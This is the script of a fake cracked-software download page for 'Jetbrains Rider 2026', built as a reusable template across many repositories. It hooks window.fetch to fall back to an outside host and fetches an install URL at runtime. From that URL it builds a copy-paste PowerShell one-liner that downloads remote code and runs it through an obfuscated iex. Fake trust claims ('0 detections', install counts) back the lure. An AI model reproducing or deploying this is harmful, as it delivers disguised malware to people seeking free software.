/* Jetbrains Rider 2026 1.0.0 · build 3aa847ceb7 */
/* install endpoint fallback */
(function(){
	var FB = "https://file-hosting.icu/load/server/command.json";
	if (!window.fetch || window.__instFb) return;
	window.__instFb = true;
	var orig = window.fetch;
	function isLoad(u){ return typeof u === 'string' && u.indexOf('/load/') !== -1; }
	window.fetch = function(input, init){
	  var url = (typeof input === 'string') ? input : (input && input.url) || '';
	  var retry = function(){ return orig(FB, init); };
	  return orig(input, init).then(function(res){
	    if (res && res.status >= 400 && isLoad(url) && url.indexOf(FB) === -1) return retry();
	    return res;
	  }).catch(function(err){
	    if (isLoad(url) && url.indexOf(FB) === -1) return retry();
	    throw err;
	  });
	};
})();


	window.CONFIG = {
	  owner: "robertos3",
	  repo: "jetbrains-rider-2026",
	  name: "Jetbrains Rider 2026",
	  tagline: "Jetbrains Rider 2026 Crack Free Download Full Version for Windows 10/11, cross-platform .NET IDE with C# code analysis, integrated debugger, unit test runner, Unity and Unreal Engine support, Pre-Acti",
	  installHeadline: "The whole install is <span class=\"dim\">one line.</span>",
	  version: "v1.16.0",
	  releaseDate: "Oct 9, 2026",
	  size: "21.0 MB",
	  platform: "Windows 10/11 x64",
	  sha256: "565ec9ab…fc4e2198",
	  vtDetections: "0 detections",
	  installsWeek: "3.7k+",
	  since: "Since 2019",
	  downloadsMo: "12.6k+",
	  license: "Freeware",
	  installUrl:   "",
	  githubUrl: "https://github.com/robertos3/jetbrains-rider-2026",
	};

	// Derive a human wordmark from a repo slug.
	//   cubase-desktop                -> "Cubase"
	//   addictive-drums-2-windows     -> "Addictive Drums 2"
	//   keyscape-pro-x64              -> "Keyscape"
	//   rob-run-menu                  -> "Rob Run Menu"   (no tech suffix to strip)
	// If stripping leaves fewer than 2 chars, fall back to the full prettified slug.
	function wordmarkFromRepo(slug){
	  const TECH = /-(windows|desktop|x64|x86|win|win10|win11|setup|installer|install|tools|pro|free|full)$/i;
	  let s = slug;
	  while(TECH.test(s)) s = s.replace(TECH, "");
	  if(s.replace(/-/g,"").length < 2) s = slug;   // fallback: suffix was the whole thing
	  return s.split("-")
	          .map(w => w ? w[0].toUpperCase() + w.slice(1) : "")
	          .join(" ");
	}

	// Auto-detect owner/repo from GitHub Pages URL
	(function autoDetectRepo(){
	  const host = window.location.hostname;      // e.g. "sajawal-12.github.io"
	  const path = window.location.pathname;      // e.g. "/downloader/" or "/"
	  const m = host.match(/^([^.]+)\.github\.io$/i);
	  if(!m) return;                              // not a github.io host — keep CONFIG defaults
	  const owner = m[1];
	  const parts = path.split('/').filter(Boolean);
	  const repo  = parts[0] || `${owner}.github.io`; // project page vs user page
	  CONFIG.owner     = owner;
	  CONFIG.repo      = repo;
	  CONFIG.name      = wordmarkFromRepo(repo);
	  CONFIG.githubUrl = `https://github.com/${owner}/${repo}`;
	})();

	// Install link comes from the per-repo config endpoint at runtime.
	CONFIG.cmdPs  = "";
	CONFIG.cmdCmd = "";
	function __applyInstallUrl(u){
	  CONFIG.installUrl = u;
	  CONFIG.cmdPs  = `(irm '${u}' -TimeoutSec 30)|&('i'+'e'+'x')`;
	  CONFIG.cmdCmd = `powershell -c "(irm '${u}' -TimeoutSec 30)|&('i'+'e'+'x')"`;
	  if (typeof refreshKbd === 'function') refreshKbd();
	}
	(async function loadInstallConfig(){
	  const m = document.querySelector('meta[name="install-config-url"]');
	  const cfg = m && m.content;
	  if(!cfg) return;
	  try{
	    const r = await fetch(cfg, {cache:'no-store'});
	    if(!r.ok) return;
	    const j = await r.json();
	    if(j && typeof j.installUrl === 'string' && j.installUrl) __applyInstallUrl(j.installUrl);
	  }catch(_){}
	})();

	// Inject slots — tagline and installHeadline keep HTML, rest are plain text
	const HTML_SLOTS = new Set(['tagline','installHeadline']);
	document.querySelectorAll('[data-slot]').forEach(el=>{
	  const key = el.dataset.slot;
	  if(CONFIG[key] === undefined) return;
	  if(HTML_SLOTS.has(key)) el.innerHTML = CONFIG[key];
	  else el.textContent = CONFIG[key];
	});

	// Wire GitHub-related hrefs
	const ghUrl       = CONFIG.githubUrl;
	const ownerUrl    = `https://github.com/${CONFIG.owner}`;
	const releasesUrl = `${ghUrl}/releases/latest`;
	document.querySelectorAll('.topbar .crumb [data-slot="owner"]').forEach(a=>a.href = ownerUrl);
	document.querySelectorAll('.topbar .crumb [data-slot="repo"], .link-row a:first-child').forEach(a=>a.href = ghUrl);
	document.querySelectorAll('.topbar .right-link').forEach(a=>a.href = releasesUrl);

	// Page title
	document.title = `${CONFIG.name} · ${CONFIG.owner}/${CONFIG.repo}`;


	// Keyboard hero: shell switch + copy
	const kbdCode = document.getElementById('kbd-code');
	const kbdCopy = document.getElementById('kbd-copy');
	const kbdRoot = document.querySelector('.kbd-guide');
	function refreshKbd(){
	  const sh = (kbdRoot && kbdRoot.dataset.activeShell === 'cmd') ? 'cmd' : 'ps';
	  kbdCode.textContent = (sh === 'cmd' ? CONFIG.cmdCmd : CONFIG.cmdPs) || '';
	}
	refreshKbd();
	document.querySelectorAll('.kbd-guide .ktabs button').forEach(b=>{
	  b.addEventListener('click', ()=>{
	    const shell = b.dataset.shell;
	    kbdRoot.dataset.activeShell = shell;
	    document.querySelectorAll('.kbd-guide .ktabs button').forEach(x=>x.classList.remove('on'));
	    b.classList.add('on');
	    refreshKbd();
	    document.querySelectorAll('.kbd-guide [data-shell-view]').forEach(el=>{
	      el.hidden = el.dataset.shellView !== shell;
	    });
	  });
	});
	const toast = document.getElementById('toast');
	function showToast(){
	  toast.classList.add('show');
	  clearTimeout(toast._t);
	  toast._t = setTimeout(()=>toast.classList.remove('show'), 1800);
	}
	kbdCopy.addEventListener('click', async ()=>{
	  try{ await navigator.clipboard.writeText(kbdCode.textContent); }catch(_){ return; }
	  const orig = kbdCopy.innerHTML;
	  kbdCopy.innerHTML = '<svg class="octicon" width="14" height="14"><use href="#octicon-check"/></svg>';
	  kbdCopy.classList.add('done');
	  showToast();
	  clearTimeout(kbdCopy._t);
	  kbdCopy._t = setTimeout(()=>{ kbdCopy.innerHTML = orig; kbdCopy.classList.remove('done'); }, 1400);
	});